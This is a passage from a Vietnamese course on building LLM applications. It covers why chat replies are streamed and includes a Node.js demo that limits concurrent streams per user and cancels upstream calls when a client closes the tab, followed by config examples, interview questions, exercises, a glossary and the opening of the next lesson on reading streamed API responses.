  <div class="lz-layer"><span class="lz-k">Tầng 2 · Chốt đồng thời</span><span class="lz-v">Giới hạn số stream đang mở mỗi người (thường chỉ <code>1</code> luồng chat đang chạy/sinh viên) cộng trần toàn VPS để không ai chiếm hết socket.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 3 · Trần token + Abort</span><span class="lz-v">Đặt <code>max_completion_tokens</code> / <code>max_tokens</code>, timeout khi stream im lặng, và nối <code>AbortController</code> để khách đóng tab là ngắt lời gọi nhà cung cấp ngay.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 4 · UI vẽ chữ an toàn</span><span class="lz-v">Hiển thị chữ stream qua text node thuần hoặc trình lọc Markdown an toàn (cấm HTML trần, chặn ảnh ngoài không tin cậy) để chunk dở dang không kích hoạt XSS.</span></div>
</div>

<h4>Demo 4 — Chặn gom nhiều stream đồng thời và cắt đốt tiền "ma" khi khách đóng tab sớm</h4>
<p>Chạy <code>chay/llm-3-1-vi-sao-streaming/04-chan-tan-cong-stream-va-bao-ve.mjs</code> để kiểm chứng hai lá chắn cốt lõi: (1) lớp <code>StreamAdmissionGuard</code> chặn một người mở nhiều stream cùng lúc và bảo vệ trần toàn VPS, và (2) đo trực tiếp lượng chữ sinh thừa khi khách đóng tab sau 5 chunk giữa bản không huỷ vs có <code>AbortController</code> (phần nối trọn vẹn từ nút Dừng trên React tới Express và provider sẽ thực hành sâu ở <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Bài 3.4</a>):</p>
<pre><code class="language-javascript">// chay/llm-3-1-vi-sao-streaming/04-chan-tan-cong-stream-va-bao-ve.mjs
// Demo 4: Bảo vệ backend streaming trước 2 rủi ro lớn:
//   (1) Chiếm sạch kết nối đồng thời (giới hạn theo người dùng &amp; toàn VPS)
//   (2) Đốt tiền "ma" khi khách đóng tab sớm mà backend không huỷ lời gọi upstream
import OpenAI from 'openai';
import { batLlmGia } from '../../cong-cu/llm-gia.mjs';

const timer = setTimeout(() =&gt; process.exit(1), 15000);
timer.unref();

// Câu trả lời dài 20 mục (~240 từ) để thấy rõ chênh lệch khi ngắt sớm
const LONG_REPLY = Array.from(
  { length: 20 },
  (_, i) =&gt; &#96;Mục&#36;{i + 1}: kiểm tra thiết bị và bàn giao phòng lab đúng giờ.&#96;
).join(' ');

const srv = await batLlmGia({
  port: 18927,
  kichBan: {
    treDauMs: 30,
    treMs: 12,
    traLoi: () =&gt; LONG_REPLY,
  },
});

const oa = new OpenAI({ baseURL: srv.baseURLOpenAI, apiKey: 'sk-demo', maxRetries: 0 });

class StreamAdmissionGuard {
  constructor({ maxPerUser = 1, maxGlobal = 3 } = {}) {
    this.maxPerUser = maxPerUser;
    this.maxGlobal = maxGlobal;
    this.activeGlobal = 0;
    this.activeByUser = new Map();
  }
  acquire(userId) {
    const u = this.activeByUser.get(userId) ?? 0;
    if (u &gt;= this.maxPerUser) return { ok: false, status: 429, code: 'TOO_MANY_USER_STREAMS' };
    if (this.activeGlobal &gt;= this.maxGlobal) return { ok: false, status: 503, code: 'SERVER_STREAM_CAPACITY_FULL' };
    this.activeByUser.set(userId, u + 1);
    this.activeGlobal++;
    return { ok: true };
  }
  release(userId) {
    const u = this.activeByUser.get(userId) ?? 0;
    if (u &lt;= 1) this.activeByUser.delete(userId);
    else this.activeByUser.set(userId, u - 1);
    this.activeGlobal = Math.max(0, this.activeGlobal - 1);
  }
}

async function runStreamWithDisconnect({ abortUpstreamOnLeave }) {
  const ac = new AbortController();
  let receivedChunks = 0;
  let receivedChars = 0;

  try {
    const stream = await oa.chat.completions.create(
      {
        model: 'MODEL_TOT',
        stream: true,
        max_completion_tokens: 400,
        messages: [{ role: 'user', content: 'Viết checklist bàn giao phòng lab dài 20 mục.' }],
      },
      abortUpstreamOnLeave ? { signal: ac.signal } : undefined
    );

    for await (const chunk of stream) {
      const delta = chunk.choices[0]?.delta?.content ?? '';
      if (!delta) continue;
      receivedChunks++;
      receivedChars += delta.length;

      // Mô phỏng người dùng đóng tab ngay sau khi thấy 5 chunk đầu tiên!
      if (receivedChunks === 5 &amp;&amp; abortUpstreamOnLeave) {
        ac.abort();
      }
    }
  } catch (err) {
    if (!(err instanceof OpenAI.APIUserAbortError || err.name === 'AbortError')) {
      throw err;
    }
  }
  return { receivedChunks, receivedChars, signalAborted: ac.signal.aborted };
}

try {
  console.log('=== PHAN 1: CHAN MO NHIEU STREAM DONG THOI (STREAM ADMISSION GUARD) ===');
  const guard = new StreamAdmissionGuard({ maxPerUser: 1, maxGlobal: 3 });
  const attempts = [
    { user: 'SE180101', note: 'stream 1 cua user A' },
    { user: 'SE180101', note: 'stream 2 cung luc cua user A (spam / mo nhieu tab)' },
    { user: 'SE180102', note: 'stream 1 cua user B' },
    { user: 'SE180103', note: 'stream 1 cua user C' },
    { user: 'SE180104', note: 'stream 1 cua user D (vuot tran toan VPS = 3)' },
  ];
  for (const a of attempts) {
    const res = guard.acquire(a.user);
    console.log(
      &#96;&#36;{a.user} (&#36;{a.note.padEnd(47)}) =&gt; &#36;{res.ok ? 'ALLOW' : &#96;BLOCK HTTP &#36;{res.status} &#36;{res.code}&#96;}&#96;
    );
  }
  guard.release('SE180101');
  console.log(&#96;Sau khi SE180101 dong stream -&gt; SE180104 thu lai =&gt; &#36;{guard.acquire('SE180104').ok ? 'ALLOW' : 'BLOCK'}&#96;);

  console.log('&#92;n=== PHAN 2: KHACH DONG TAB SOM — KHONG HUY UPSTREAM VS CO ABORT ===');
  const noAbort = await runStreamWithDisconnect({ abortUpstreamOnLeave: false });
  const withAbort = await runStreamWithDisconnect({ abortUpstreamOnLeave: true });
  await new Promise((r) =&gt; setTimeout(r, 80)); // chờ server ghi nhận sự kiện đóng socket

  const savedPct = Math.round(((noAbort.receivedChars - withAbort.receivedChars) / noAbort.receivedChars) * 100);
  console.log(
    &#96;Khong huy upstream | Chunks nhan: &#36;{String(noAbort.receivedChunks).padStart(3)} | Ky tu sinh: &#36;{String(noAbort.receivedChars).padStart(4)} | Server huy=&#36;{srv.nhatKy[0].huy}&#96;
  );
  console.log(
    &#96;Co AbortController | Chunks nhan: &#36;{String(withAbort.receivedChunks).padStart(3)} | Ky tu sinh: &#36;{String(withAbort.receivedChars).padStart(4)} | Server huy=&#36;{srv.nhatKy[1].huy} | signalAborted=&#36;{withAbort.signalAborted}&#96;
  );
  console.log(&#96;Ket qua: Huy upstream som cat giam ~&#36;{savedPct}% luong ky tu sinh thua khi nguoi dung roi di.&#96;);
} finally {
  await srv.dong();
}</code></pre>
<div class="out">=== PHAN 1: CHAN MO NHIEU STREAM DONG THOI (STREAM ADMISSION GUARD) ===
SE180101 (stream 1 cua user A                            ) =&gt; ALLOW
SE180101 (stream 2 cung luc cua user A (spam / mo nhieu tab)) =&gt; BLOCK HTTP 429 TOO_MANY_USER_STREAMS
SE180102 (stream 1 cua user B                            ) =&gt; ALLOW
SE180103 (stream 1 cua user C                            ) =&gt; ALLOW
SE180104 (stream 1 cua user D (vuot tran toan VPS = 3)   ) =&gt; BLOCK HTTP 503 SERVER_STREAM_CAPACITY_FULL
Sau khi SE180101 dong stream -&gt; SE180104 thu lai =&gt; ALLOW

=== PHAN 2: KHACH DONG TAB SOM — KHONG HUY UPSTREAM VS CO ABORT ===
Khong huy upstream | Chunks nhan: 240 | Ky tu sinh: 1130 | Server huy=false
Co AbortController | Chunks nhan:   5 | Ky tu sinh:   24 | Server huy=true | signalAborted=true
Ket qua: Huy upstream som cat giam ~98% luong ky tu sinh thua khi nguoi dung roi di.</div>

<p>Để ý một chi tiết rất đáng giá ở Phần 2: dòng <code>Server huy=true</code> chứng minh máy chủ LLM giả đã nhận được tín hiệu đóng socket và thoát hẳn vòng lặp sinh chữ, cắt lượng ký tự sinh thừa từ <code>1.130</code> xuống chỉ còn <code>24</code> (<strong>tiết kiệm ~98%</strong>). Và nhớ luôn đặt <code>guard.release(userId)</code> bên trong khối <code>finally</code> của route Express — nếu không, chỉ cần một lỗi ném ra giữa chừng là suất của sinh viên đó bị kẹt vĩnh viễn!</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Quên khối <code>finally</code> khi trả suất stream, hoặc chỉ lưu biến đếm trong RAM khi chạy nhiều container backend.</strong> Nếu stream phía trên văng lỗi mà bạn quên gọi <code>guard.release(userId)</code>, sinh viên đó sẽ bị chặn cứng HTTP <code>429</code> tới tận khi khởi động lại server. Luôn trả suất trong <code>finally</code> — và khi mở rộng ra nhiều container, chuyển khoá suất stream sang Redis có thời gian tự hết hạn (TTL) để container sập đột ngột không để lại khoá "ma".</p></div>

<h3>5. Ở công ty làm thế nào</h3>
<p>Khi đưa tính năng AI streaming vào sản phẩm thật ở doanh nghiệp (như khi bạn đi OJT ở FPT Software hay vận hành cuongthai.com), các nhóm kỹ thuật kết hợp trải nghiệm mượt với kỷ luật vận hành chặt chẽ:</p>
<ul>
  <li><strong>Một bảng cấu hình chung qua biến môi trường cho cả "việc → model" lẫn "việc → chế độ giao nhận":</strong> Giống cách <strong>cuongthai.com</strong> map <em>việc → model</em> bằng biến môi trường (model rẻ cho việc máy đọc, model tốt cho việc người đọc từng chữ) và giữ các job AI chạy nền <strong>mặc định TẮT</strong> kèm trần chi phí ngày hai mức (mềm cắt việc chạy nền, cứng cắt tất cả), backend công ty khai báo rõ <code>delivery: 'stream_sse' | 'sync_json' | 'background_job'</code>, <code>maxCompletionTokens</code> và <code>timeoutMs</code> tập trung ở một tệp cấu hình có review trên Git — không tự ý bật/tắt rải rác từng route.</li>
  <li><strong>Tách bảng giám sát riêng cho TTFT và cảnh báo "stream giả":</strong> Ghi log cấu trúc cho từng lượt gọi (tuyệt đối không log nguyên văn nội dung nhạy cảm của người dùng): <code>task</code>, <code>model</code>, <code>promptVersion</code>, <code>ttftMs</code>, <code>itlP95Ms</code>, <code>spreadPct</code>, <code>totalMs</code>, <code>aborted</code> và <code>usage</code> thật (bạn sẽ học sâu phần log và giám sát ở khoá <a href="/courses/observability-monitoring">Observability &amp; Monitoring</a>). Cài cảnh báo nếu <code>spreadPct</code> tụt bất thường — cách này bắt ngay lỗi cấu hình nginx vừa deploy trước khi khách hàng kịp phàn nàn.</li>
  <li><strong>Dùng trạng thái UI tức thì để lấp khoảng chờ trước Token #1:</strong> Kể cả khi stream thật, pha prefill hoặc tra cứu tool vẫn có thể tốn 1–2 giây trước khi chữ đầu tiên xuất hiện. Giao diện chuẩn hiển thị ngay huy hiệu trạng thái trong vòng 100 ms (<em>"Đang gửi..." → "Đang tra lịch phòng B201..." → chữ chạy dần</em>) kèm nút <strong>Dừng</strong> dễ bấm — xoá cảm giác im lặng chết chóc mà không lừa người dùng.</li>
  <li><strong>Đo cả ảnh hưởng của prompt tới TTFT khi review PR:</strong> Vì system prompt càng dài thì pha prefill càng nặng, khi duyệt thay đổi prompt trên bộ ví dụ thử cố định (từ <a href="/courses/llm-apps/learn?lessonSlug=llm-2-4-do-luong-prompt">Bài 2.4</a>), đội ngũ kiểm song song cả độ chính xác, mức tăng token lẫn <code>TTFT p95</code>.</li>
  <li><strong>Vẫn ghi sổ <code>usage</code> thật khi bật streaming:</strong> Với API kiểu OpenAI, luôn truyền <code>stream_options: { include_usage: true }</code>; với Anthropic Messages, ghép <code>message_start.message.usage.input_tokens</code> với <code>message_delta.usage.output_tokens</code>. Nếu stream bị huỷ giữa chừng trước sự kiện kết thúc, vẫn ghi một mức ước lượng theo số ký tự đã sinh để trần chi phí ngày không bị mù.</li>
</ul>

<p>Dưới đây là cách đổi sạch sẽ từ máy chủ giả sang nhà cung cấp thật bằng biến môi trường trên máy bạn <em>(đoạn này không chạy trong bài — cần khoá API thật đặt trong <code>process.env</code>; hành vi gọi SDK và bảng chính sách tương đương đã chạy thật ở Demo 1–4 phía trên)</em>:</p>
<pre><code class="language-javascript">// config/llm-tasks.mjs — Bảng phân việc production (model + chế độ giao nhận + trần token từ biến môi trường)
import OpenAI from 'openai';

export const llmClient = new OpenAI({
  apiKey: process.env.LLM_API_KEY,       // TUYỆT ĐỐI không viết cứng hay lộ ra frontend
  baseURL: process.env.LLM_BASE_URL,     // đổi URL máy chủ giả -&gt; URL cổng/nhà cung cấp thật
});

export const TASK_ROUTES = {
  interactive_chat: {
    model: process.env.LLM_MODEL_CHAT || 'MODEL_TOT',
    delivery: 'stream_sse',              // người dùng đọc trực tiếp -&gt; tối ưu TTFT
    maxCompletionTokens: 800,
    includeUsage: true,                  // vẫn ghi log token thật khi đang stream
  },
  classify_intent: {
    model: process.env.LLM_MODEL_FAST || 'MODEL_RE',
    delivery: 'sync_json',               // máy đọc -&gt; kiểm bằng Zod
    maxCompletionTokens: 64,
  },
  nightly_iot_digest: {
    model: process.env.LLM_MODEL_FAST || 'MODEL_RE',
    delivery: 'background_job',          // worker chạy nền -&gt; không giữ request HTTP
    enabled: process.env.ENABLE_BG_AI_JOBS === 'true', // mặc định TẮT
    maxCompletionTokens: 1200,
  },
};</code></pre>

<p><strong>Mạch học tiếp theo trong Chương 3:</strong> Khi đã hiểu chắc <em>vì sao</em> và <em>khi nào</em> cần streaming, bạn sẽ mở nắp ca-pô xem từng event/chunk thô của OpenAI và Anthropic ở <a href="/courses/llm-apps/learn?lessonSlug=llm-3-2-stream-api">Bài 3.2</a>, chuyển tiếp SSE mượt qua Express và nginx không bị giữ đệm ở <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Bài 3.3</a>, và nối cơ chế huỷ giữa chừng hoàn chỉnh từ nút Dừng trên React tới API nhà cung cấp ở <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Bài 3.4</a>. Sau đó, toàn bộ phần này được lắp vào app thật Node + React (<a href="/courses/llm-apps/learn?lessonSlug=llm-8-1-backend-node">Bài 8.1</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-8-2-frontend-stream">Bài 8.2</a>), FastAPI (<a href="/courses/llm-apps/learn?lessonSlug=llm-9-1-backend-fastapi">Bài 9.1</a>), và kết hợp streaming + tool calling ở <a href="/courses/llm-apps/learn?lessonSlug=llm-10-2-xay-dung">Bài 10.2</a>.</p>

<h3>6. Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>[Intern / Fresher] "Vì sao app chat AI hay dùng streaming thay vì trả một cục JSON? Streaming có làm model chạy xong nhanh hơn không?"</strong>
    <ul>
      <li><em>Câu trả lời mẫu ngắn:</em> Streaming <strong>không</strong> giảm tổng thời gian GPU sinh câu trả lời — tổng thời gian gần như giữ nguyên. Giá trị lớn nhất của nó là <strong>độ trễ cảm nhận (perceived latency)</strong>: kéo Time-to-First-Token (TTFT) từ ~8 giây màn hình trắng xuống dưới 1 giây để người dùng thấy hệ thống đang chạy, bắt đầu đọc ngay, không sốt ruột bấm Gửi lặp lại gây tốn gấp 2–3 lần tiền API, và có thể bấm Dừng sớm nếu câu trả lời đi lệch hướng.</li>
      <li><em>Câu hỏi đào sâu "vì sao" tiếp theo:</em> "Ngoài UX, streaming có giúp gì cho hạ tầng mạng không?" — Có: việc liên tục đẩy byte qua SSE giúp tránh lỗi proxy rìa mạng cắt kết nối im lặng (như Cloudflare cắt request đứng im quá ~100–125 giây bằng lỗi HTTP 524).</li>
      <li><em>Lỗi trả lời hay gặp:</em> Nói "streaming làm model tính toán nhanh gấp đôi" hoặc nhầm streaming với caching.</li>
    </ul>
  </li>
  <li><strong>[Fresher → 1–2 năm] "TTFT là gì, những yếu tố nào làm TTFT tăng, và vì sao chỉ mỗi TTFT là chưa đủ để khẳng định trải nghiệm streaming mượt?"</strong>
    <ul>
      <li><em>Câu trả lời mẫu ngắn:</em> TTFT (Time-to-First-Token) là khoảng thời gian từ lúc gửi request tới lúc hiển thị mẩu chữ đầu tiên. TTFT tăng theo độ trễ mạng/hàng đợi, độ dài pha <strong>prefill</strong> (system prompt phình to, lịch sử chat không cắt bớt, quá nhiều schema tool), thời gian suy luận ẩn của model reasoning, và bộ đệm proxy. Chỉ nhìn TTFT là chưa đủ vì một stream có TTFT nhanh vẫn có thể khựng giữa chừng do <strong>độ giật ITL (Inter-Token Latency jitter)</strong> cao, hoặc một cổng trung gian gom hết chunk rồi xả một cục.</li>
      <li><em>Câu hỏi đào sâu "vì sao" tiếp theo:</em> "Làm sao viết code chứng minh một cổng LLM không bị 'stream giả'?" — Ghi lại mốc thời gian nhận từng chunk, tính <code>spreadPct = (lastChunkAt - firstChunkAt) / totalMs</code> cùng ITL trung bình/p95; stream giả có độ trải rất thấp (ví dụ &lt; 15%), khoảng cách chunk sát ~1 ms và tốc độ xả vọt cao phi tự nhiên.</li>
      <li><em>Lỗi trả lời hay gặp:</em> Chỉ đo tổng thời gian trung bình hoặc thấy header <code>Content-Type: text/event-stream</code> là mặc nhiên tin chữ đang chảy dần thật.</li>
    </ul>
  </li>
  <li><strong>[1–2 năm] "Nêu ba tình huống cụ thể mà bạn cố tình KHÔNG dùng streaming cho lời gọi LLM."</strong>
    <ul>
      <li><em>Câu trả lời mẫu ngắn:</em> (1) <strong>Việc chạy nền / chạy theo lịch</strong> (như báo cáo tổng hợp ban đêm) vì không có người ngồi xem chữ chạy — chạy non-streaming trong hàng đợi/worker với cờ bật tường minh và trần chi phí; (2) <strong>Trích xuất JSON có cấu trúc cho máy đọc hoặc phân loại siêu ngắn</strong> vì code không thể <code>JSON.parse()</code> nửa chuỗi cụt; (3) <strong>Cần kiểm duyệt an toàn/pháp lý trọn câu trước khi hiển thị</strong> để tránh hiện thông tin sai ra màn hình rồi mới kiểm (hoặc bài toán cache nguyên câu FAQ trên Redis).</li>
      <li><em>Câu hỏi đào sâu "vì sao" tiếp theo:</em> "Nếu người dùng bấm nút tạo báo cáo tổng hợp nhiều tài liệu mất ~2 phút ngay trên web thì nên stream hay chạy nền?" — Nên đẩy sang việc chạy nền bất đồng bộ (<code>202 Accepted</code> + kiểm trạng thái/thông báo khi xong) để người dùng đóng tab hay Cloudflare 524 không làm mất trắng 2 phút tiền token.</li>
      <li><em>Lỗi trả lời hay gặp:</em> Xem <code>stream: true</code> là mặc định cho mọi chỗ gọi LLM, kể cả cron job hay bộ phân loại 5 token.</li>
    </ul>
  </li>
  <li><strong>[3+ năm] "Người dùng báo khung chat SSE lên production vẫn đứng im 8 giây rồi văng ra cả cục chữ, trong khi chạy localhost rất mượt. Bạn chẩn đoán thế nào, và bảo vệ VPS khỏi bị lạm dụng kết nối streaming ra sao?"</strong>
    <ul>
      <li><em>Câu trả lời mẫu ngắn:</em> Đo TTFT, ITL p95 và <code>spreadPct</code> tách rời theo từng chặng (gọi thẳng cổng LLM → container Express → qua nginx → qua Cloudflare) để khoanh đúng tầng đang giữ đệm: thủ phạm hay gặp nhất là <code>proxy_buffering</code> của nginx (sửa bằng <code>X-Accel-Buffering: no</code>), middleware nén gzip của Express không flush, hoặc cổng LLM phía trên "stream giả". Để bảo vệ VPS, dựng đủ 4 lớp: xác thực + giới hạn câu hỏi theo người/IP, <strong>Stream Admission Guard</strong> chặn số stream đồng thời theo người dùng và toàn VPS (nhả suất trong <code>finally</code>, dùng Redis TTL khi chạy nhiều bản sao), trần <code>max_completion_tokens</code>, và nối <code>AbortController</code> huỷ upstream khi khách đóng tab để cắt đốt tiền "ma".</li>
      <li><em>Câu hỏi đào sâu "vì sao" tiếp theo:</em> "Khi chạy test tải gặp lỗi <code>Upstream stream ended without a terminal response event</code> rải rác — bạn có đổi ngay model không?" — Không: kiểm tra trước xem có tiến trình/phép đo nào đang chạy chồng làm nghẽn cổng hay VPS không rồi mới đo lại trong điều kiện sạch, tránh kết luận oan cho model.</li>
      <li><em>Lỗi trả lời hay gặp:</em> Chỉ kiểm tra streaming trên <code>localhost</code> (bỏ sót tầng nginx/CDN) hoặc quên huỷ lời gọi LLM upstream khi trình duyệt ngắt kết nối.</li>
    </ul>
  </li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
  <ol>
    <li>Chạy Demo 1 (<code>node chay/llm-3-1-vi-sao-streaming/01-tam-ly-cho-va-bao-retry.mjs</code>). Thử sửa <code>USER_PATIENCE_MS</code> từ <code>300</code> xuống <code>200</code> và <code>MAX_RETRY_CLICKS</code> từ <code>2</code> lên <code>3</code> rồi chạy lại. Quan sát chế độ <code>buffered</code> nhảy lên <code>4</code> request trùng lặp trong khi <code>stream</code> vẫn giữ nguyên <code>1</code>.</li>
    <li>Mở <code>chay/llm-3-1-vi-sao-streaming/02-do-4-chi-so-ttft-itl-jitter.mjs</code> và thêm một máy chủ giả thứ 4 (<code>port: 18928</code>) mô phỏng đường truyền nhả chữ rất chậm (<code>treDauMs: 80, treMs: 55</code>). Chạy lại và so sánh <code>TTFT</code>, <code>ITL avg/p95</code> và <code>Rate</code> với Hồ sơ A — thấy rõ TTFT đẹp nhưng ITL cao vẫn khiến chữ chạy lê thê.</li>
    <li>Trong <code>chay/llm-3-1-vi-sao-streaming/03-bo-dinh-tuyen-stream-hay-khong.mjs</code>, thêm mục thứ 4 là <code>extract_booking</code> vào <code>DELIVERY_POLICY</code> với <code>mode: 'sync_json'</code> và gắn thêm route <code>POST /api/labflow/extract-booking</code> dùng schema đặt phòng (<code>roomCode</code>, <code>date</code>, <code>seats</code> — nhánh theo schema đã có sẵn trong <code>kichBan.json(schema)</code>; nếu bạn đổi tên trường thì cập nhật thêm nhánh tương ứng trong <code>kichBan.json(schema)</code>) kèm kiểm Zod và bọc <code>JSON.parse</code> trong <code>try/catch</code>. Xác nhận <code>llmSrv.nhatKy</code> ghi nhận <code>stream: false</code> cho route mới trong khi <code>interactive_chat</code> vẫn là <code>stream: true</code>.</li>
    <li>Trong <code>chay/llm-3-1-vi-sao-streaming/04-chan-tan-cong-stream-va-bao-ve.mjs</code>, đổi mốc khách đóng tab từ <code>receivedChunks === 5</code> sang <code>receivedChunks === 20</code> rồi chạy lại. Quan sát phần trăm ký tự tiết kiệm thay đổi ra sao trong khi <code>Server huy=true</code> và <code>signalAborted=true</code> vẫn xác nhận việc ngắt sạch phía upstream.</li>
  </ol>
  <p><strong>Đạt khi:</strong> cả bốn tệp sau khi chỉnh đều chạy cục bộ thành công (mã thoát <code>0</code>), thấy rõ <code>Requests: 4</code> so với <code>1</code> ở Demo 1, phân biệt được ITL mượt và chậm ở Demo 2, thấy route <code>sync_json</code> mới ghi <code>stream: false</code> trong <code>llmSrv.nhatKy</code> ở Demo 3, và xác nhận <code>Server huy=true</code> ở Demo 4.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Streaming (trả phản hồi từng phần)</span><span class="v">Đẩy từng mẩu chữ LLM vừa sinh về ngay cho người dùng thay vì chờ xong toàn bộ câu trả lời mới gửi một lần.</span></div>
  <div class="kv"><span class="k">TTFT — Time-to-First-Token (thời gian tới token đầu tiên)</span><span class="v">Khoảng thời gian từ lúc gửi request tới khi mẩu chữ đầu tiên hiện ra trên màn hình — chỉ số UX quan trọng nhất.</span></div>
  <div class="kv"><span class="k">ITL / TPOT (độ trễ giữa hai token / thời gian mỗi token đầu ra)</span><span class="v">Khoảng chờ giữa các mẩu chữ liên tiếp sau token đầu, quyết định chữ chạy mượt hay giật cục (jitter).</span></div>
  <div class="kv"><span class="k">Prefill (pha đọc toàn bộ đầu vào)</span><span class="v">Bước đầu tiên khi LLM phải xử lý toàn bộ token đầu vào (system prompt, lịch sử chat, tool) trước khi sinh được token đầu ra thứ nhất.</span></div>
  <div class="kv"><span class="k">Fake Stream (stream giả)</span><span class="v">Endpoint mang header SSE nhưng bị cổng hoặc proxy giữ đệm toàn bộ rồi xả dồn ở cuối với độ trải (spread) gần như bằng 0.</span></div>
  <div class="kv"><span class="k">Retry Storm (cơn bão bấm gửi lại)</span><span class="v">Người dùng mất kiên nhẫn trước màn hình trắng nên bấm Gửi/F5 nhiều lần, làm nhân bản request và hoá đơn token.</span></div>
  <div class="kv"><span class="k">Ghost Billing (đốt tiền "ma")</span><span class="v">Tiếp tục trả tiền cho nhà cung cấp LLM sinh hết câu trả lời dù người dùng đã đóng tab vì backend quên huỷ lời gọi upstream.</span></div>
  <div class="kv"><span class="k">Delivery Policy Table (bảng chính sách giao nhận)</span><span class="v">Bảng cấu hình tập trung quy định mỗi tác vụ AI dùng model nào, trần token bao nhiêu và đi làn nào (<code>stream_sse</code>, <code>sync_json</code> hay <code>background_job</code>).</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>Streaming không làm LLM chạy xong nhanh hơn về tổng thời gian, nhưng biến 8 giây màn hình trắng im lặng thành phản hồi dưới 1 giây — chặn ngay cơn bão bấm gửi lại làm tốn gấp nhiều lần token.</li>
  <li>Luôn đo đủ bộ 4 chỉ số — <strong>TTFT</strong>, <strong>ITL (avg/p95)</strong>, <strong>tốc độ chảy</strong>, <strong>Total Latency</strong> kèm <strong>Spread (%)</strong> — để phân biệt stream mượt thật với prefill nặng hay "stream giả" bị giữ đệm.</li>
  <li>Prompt càng dài và model suy luận càng lâu thì TTFT càng cao; hãy giữ prompt gọn và hiện trạng thái xử lý ngay trong 100 ms đầu để xoá khoảng im lặng khó hiểu.</li>
  <li><strong>Không</strong> bật streaming cho mọi thứ: việc máy đọc JSON hoặc phân loại ngắn dùng HTTP đồng bộ không stream; việc nặng hoặc chạy theo lịch đưa sang việc chạy nền (và giữ <strong>mặc định TẮT</strong>); nội dung rủi ro cao cần kiểm duyệt trước khi hiển thị.</li>
  <li>Kết nối streaming giữ mở socket lâu xuyên qua Cloudflare, nginx và backend: bảo vệ VPS bằng chốt giới hạn đồng thời theo người dùng và toàn server (luôn nhả trong <code>finally</code>), đặt trần token, lọc XSS từng phần trên UI và nối <code>AbortController</code> để ngắt upstream khi khách đóng tab sớm.</li>
  <li>Các bài tiếp theo trong Chương 3 sẽ mổ xẻ định dạng event/chunk thô (<a href="/courses/llm-apps/learn?lessonSlug=llm-3-2-stream-api">Bài 3.2</a>), chuyển tiếp SSE qua Express và nginx không gom đệm (<a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Bài 3.3</a>), và huỷ stream hoàn chỉnh (<a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Bài 3.4</a>).</li>
</ul>

<a class="link-card" href="https://docs.anthropic.com/en/api/messages" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Tài liệu Anthropic Messages API — Streaming &amp; Usage</span><span class="lc-sub">Đặc tả chính thức về vòng đời stream của Messages API, các khối delta văn bản, stop_reason và đếm token.</span></span>
</a>
<a class="link-card" href="https://platform.openai.com/docs/api-reference/chat" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">Tài liệu OpenAI Chat Completions API</span><span class="lc-sub">Tham chiếu chính thức cho stream: true, stream_options.include_usage, max_completion_tokens và cấu trúc chunk.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/Server-sent_events" target="_blank" rel="noopener">
  <span class="lc-ico">🌊</span>
  <span class="lc-body"><span class="lc-title">MDN — Sử dụng Server-Sent Events (SSE)</span><span class="lc-sub">Hướng dẫn rõ ràng về định dạng text/event-stream, các header cần thiết và cách đọc dữ liệu từng phần trên trình duyệt.</span></span>
</a>
<a class="link-card" href="https://html.spec.whatwg.org/multipage/server-sent-events.html" target="_blank" rel="noopener">
  <span class="lc-ico">📐</span>
  <span class="lc-body"><span class="lc-title">Chuẩn WHATWG HTML — Server-Sent Events</span><span class="lc-sub">Đặc tả kỹ thuật gốc về giao thức dòng sự kiện SSE, dòng chú thích giữ kết nối (ping) và vòng đời kết nối.</span></span>
</a>
<a class="link-card" href="https://genai.owasp.org/llm-top-10/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 cho ứng dụng LLM</span><span class="lc-sub">Danh mục rủi ro bảo mật chuẩn ngành gồm Prompt Injection (LLM01), xử lý output không an toàn và tiêu thụ tài nguyên không giới hạn.</span></span>
</a>
</div>
`,
    },
    {
      title: "3.2 — Consuming a streamed API response|||3.2 — Đọc response dạng stream từ API",
      slug: "llm-3-2-stream-api",
      type: "LESSON",
      isFreePreview: true,
      description: "Hiểu giao thức SSE thật của OpenAI và Anthropic khi bật stream: true, đọc từng event/chunk bằng SDK lẫn fetch + ReadableStream không vỡ chữ tiếng Việt, và ghép chunk an toàn kể cả khi có tool delta, chạm max_tokens hay đứt luồng giữa chừng.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 3 · Lesson 3.2 · Streaming responses</span>
<h2>What actually flows over the wire when you set stream: true — and how to read and reassemble every chunk safely</h2>
<p class="lead">In <a href="/courses/llm-apps/learn?lessonSlug=llm-3-1-vi-sao-streaming">Lesson 3.1</a>, you proved <em>why</em> streaming eliminates the 8-second blank screen and prevents 3x retry storms. Now let us open the hood. When you flip <code>stream: true</code> in a request, the LLM stops returning a single JSON object and starts pushing a live stream of tiny <strong>Server-Sent Events (SSE)</strong> frames. In this lesson, you will inspect the exact wire formats of both <strong>OpenAI Chat Completions</strong> and <strong>Anthropic Messages</strong>, read events cleanly with official SDKs, write a resilient raw <code>fetch</code> + <code>ReadableStream</code> SSE parser that never corrupts Vietnamese UTF-8 characters across TCP packet boundaries, and build a production <code>StreamAccumulator</code> that reassembles text, tool-call JSON fragments, usage metadata, and mid-flight stream drops.</p>

<h3>1. What stream: true actually changes on the wire</h3>
